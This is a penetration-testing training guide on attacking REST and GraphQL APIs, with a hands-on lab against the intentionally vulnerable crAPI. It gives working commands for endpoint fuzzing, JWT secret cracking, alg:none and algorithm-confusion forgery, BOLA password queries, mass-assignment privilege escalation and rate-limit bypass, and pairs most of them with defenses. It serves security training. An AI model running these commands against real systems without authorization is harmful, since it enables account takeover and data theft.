# Option A — API Security Testing (Web Application Attacks)

Modern applications expose REST, GraphQL, and SOAP APIs. API security testing is a distinct skill set from traditional web app testing.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | HTTP/HTTPS API endpoints, JSON/XML payloads, authentication tokens |
| **L6 Presentation** | JWT encoding/signing, Base64, JSON serialization |
| **L5 Session** | Bearer tokens, API keys, OAuth flows |
| **L4 Transport** | TCP 443 (HTTPS), TCP 80 (HTTP) |

---

## Logical Order

```
1. Discover API endpoints (documentation, fuzzing, JS file analysis)
2. Map authentication mechanism (API key, JWT, OAuth, Basic)
3. Test for BOLA/IDOR (access other users' objects)
4. Test for broken authentication (weak JWT, leaked keys)
5. Test for injection (SQLi, NoSQLi, Command injection in API params)
6. Test rate limiting and mass assignment
7. Test GraphQL introspection and mutation abuse
8. Document all findings
```

---

## Tools

### ffuf — Fast Web Fuzzer (API Endpoint Discovery)

```bash
# Install
sudo apt install ffuf -y

# Fuzz API endpoints
ffuf -u http://target.com/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt

# Fuzz with common API versions
ffuf -u http://target.com/FUZZ/users -w /usr/share/seclists/Discovery/Web-Content/api/api-seen-in-wild.txt

# POST request fuzzing
ffuf -u http://target.com/api/login \
  -X POST \
  -H "Content-Type: application/json" \
  -d '{"username":"FUZZ","password":"password"}' \
  -w /usr/share/seclists/Usernames/top-usernames-shortlist.txt

# Filter by response code
ffuf -u http://target.com/api/FUZZ -w wordlist.txt -fc 404

# Filter by response size
ffuf -u http://target.com/api/FUZZ -w wordlist.txt -fs 1234

# Match specific status codes
ffuf -u http://target.com/api/FUZZ -w wordlist.txt -mc 200,201,301,302,401,403

# Rate limiting (requests per second)
ffuf -u http://target.com/api/FUZZ -w wordlist.txt -rate 50

# Output to file
ffuf -u http://target.com/api/FUZZ -w wordlist.txt -o /tmp/ffuf_out.json -of json

# Fuzz numeric IDs (BOLA/IDOR)
ffuf -u "http://target.com/api/users/FUZZ" \
  -w <(seq 1 1000) \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -mc 200
```

**OSI Layer:** L7  
**Weakness exposed:** Undocumented endpoints, debug endpoints, versioned APIs, BOLA/IDOR  
**Defense:** API gateway with allowlisted paths; disable debug endpoints in production

---

### Kiterunner — API-Aware Content Discovery

```bash
# Install
wget https://github.com/assetnote/kiterunner/releases/latest/download/kr-linux-amd64 \
  -O /usr/local/bin/kr
chmod +x /usr/local/bin/kr

# Scan with built-in wordlist
kr scan http://target.com/api -w /usr/share/kiterunner/routes-large.kite

# Use text wordlist
kr brute http://target.com -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt

# With custom headers (auth)
kr scan http://target.com/api -w routes-large.kite \
  -H "Authorization: Bearer TOKEN"
```

---

### JWT Tool — JWT Attack Suite

```bash
# Install
sudo apt install python3-jwt -y
git clone https://github.com/ticarpi/jwt_tool /opt/jwt_tool

# Decode and inspect a JWT
python3 /opt/jwt_tool/jwt_tool.py eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWRtaW4ifQ.xxx

# Crack HS256 JWT secret
python3 /opt/jwt_tool/jwt_tool.py TOKEN -C -d /usr/share/wordlists/rockyou.txt

# Algorithm confusion: RS256 → HS256 (sign with public key)
python3 /opt/jwt_tool/jwt_tool.py TOKEN -X k -pk /tmp/public.pem

# None algorithm attack (remove signature)
python3 /opt/jwt_tool/jwt_tool.py TOKEN -X a

# Modify payload claims
python3 /opt/jwt_tool/jwt_tool.py TOKEN -T
# Interactive: change "user":"user" to "user":"admin"

# Inject into requests via Burp integration
python3 /opt/jwt_tool/jwt_tool.py TOKEN -T -S hs256 -p "secret"
```

**OSI Layer:** L7, L6 (token encoding)  
**Weakness exposed:** Weak JWT secrets, algorithm confusion, none algorithm, claim tampering  
**Defense:** Strong random secret (≥256 bits); reject `alg:none`; validate all claims server-side

---

### Arjun — HTTP Parameter Discovery

```bash
# Install
sudo apt install arjun -y
# Or: pip3 install arjun

# Find hidden GET parameters
arjun -u http://target.com/api/endpoint

# POST parameters
arjun -u http://target.com/api/endpoint -m POST

# JSON body
arjun -u http://target.com/api/endpoint -m JSON

# With custom headers
arjun -u http://target.com/api/users -m GET \
  -H "Authorization: Bearer TOKEN"

# Save output
arjun -u http://target.com/api/endpoint -oJ /tmp/params.json
```

**OSI Layer:** L7  
**Weakness exposed:** Hidden parameters that bypass authorization or change behavior  
**Defense:** No hidden params in production; server validates all received params

---

### GraphQL Testing (Manual + Automated)

```bash
# Check if GraphQL introspection is enabled
curl -s -X POST http://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name } } }"}'

# Full introspection dump
curl -s -X POST http://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { queryType { name } mutationType { name } types { name kind fields { name args { name type { name kind ofType { name kind } } } } } } }"}'

# GraphQL Voyager (visualize schema — browser tool)
# Or use InQL Burp extension

# Test for IDOR in queries
curl -X POST http://target.com/graphql \
  -H "Authorization: Bearer USER_TOKEN" \
  -d '{"query":"{ user(id: 2) { email password } }"}'
# Should only return your own data — if it returns user 2, that's BOLA

# Mutation abuse (mass assignment)
curl -X POST http://target.com/graphql \
  -H "Authorization: Bearer USER_TOKEN" \
  -d '{"query":"mutation { updateUser(id:1, role:\"admin\") { id role } }"}'

# Batch query abuse (bypass rate limiting)
curl -X POST http://target.com/graphql \
  -d '[{"query":"{ user(id:1) { password } }"},{"query":"{ user(id:2) { password } }"}]'

# InQL — Burp extension for GraphQL
# Burp → Extender → BApp Store → InQL
```

**OSI Layer:** L7  
**Weakness exposed:** Introspection → full schema leak; BOLA; mass assignment; no rate limiting  
**Defense:** Disable introspection in production; field-level auth; depth/complexity limits; rate limiting

---

### Postman / Newman — API Testing

```bash
# Newman (Postman CLI)
sudo apt install nodejs npm -y
npm install -g newman

# Run a Postman collection
newman run collection.json

# Run with environment
newman run collection.json -e environment.json

# Output HTML report
newman run collection.json -r htmlextra --reporter-htmlextra-export /tmp/api_report.html

# Test all endpoints with authentication
newman run api_tests.json -H "Authorization: Bearer TOKEN"
```

---

### OAuth / SAML Testing (Manual via Burp)

```bash
# OAuth2 attack checklist in Burp:
# 1. Capture authorization code flow
# 2. Test CSRF on redirect_uri parameter
#    - Modify redirect_uri to attacker domain
#    - If accepted: steal auth code
# 3. Test state parameter — if missing or static = CSRF possible
# 4. Test scope manipulation (request more scopes)
# 5. Token leakage in Referer header

# SAML attacks
# - Intercept SAML assertion in Burp
# - Modify XML: change email/username before forwarding
# - XXE in SAML (if XML parser vulnerable)
# - Signature wrapping attack
```

---

## Hands-On Lab Scenario

**Target:** DVWA API or deploy OWASP crAPI (Completely Ridiculous API) locally

```bash
# Deploy crAPI (intentionally vulnerable REST API)
docker-compose -f /opt/crapi/docker-compose.yml up -d
# Access: http://localhost:8888

# Step 1 — Discover endpoints
ffuf -u http://localhost:8888/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,201,401,403

# Step 2 — Get JWT after login
curl -X POST http://localhost:8888/identity/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"user@test.com","password":"Password1@"}' | python3 -m json.tool

# Step 3 — Decode and inspect JWT
python3 /opt/jwt_tool/jwt_tool.py <TOKEN>

# Step 4 — BOLA test: access other users' resources
curl http://localhost:8888/community/api/v2/community/posts/recent \
  -H "Authorization: Bearer TOKEN" | python3 -m json.tool
# Try IDs of other users

# Step 5 — Mass assignment
curl -X PUT http://localhost:8888/identity/api/v2/user/dashboard \
  -H "Authorization: Bearer TOKEN" \
  -d '{"name":"hacked","available_credit":999999}'

# Step 6 — Document: endpoint, method, payload, response, impact
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| BOLA/IDOR | Access other users' data | Server-side authorization per object |
| Weak JWT secret | Forge any identity | 256-bit random secret; asymmetric RS256 |
| Algorithm confusion (RS256→HS256) | Sign JWT with public key | Reject alg header; hardcode expected algorithm |
| GraphQL introspection enabled | Full schema leak → targeted attacks | Disable in production |
| No rate limiting on API | Brute-force, enumeration, DoS | Rate limit per user/IP; exponential backoff |
| Mass assignment | Privilege escalation, data manipulation | Allowlist accepted fields; never bind request to model directly |
| Hidden parameters | Unintended functionality abuse | Document and audit all parameters |
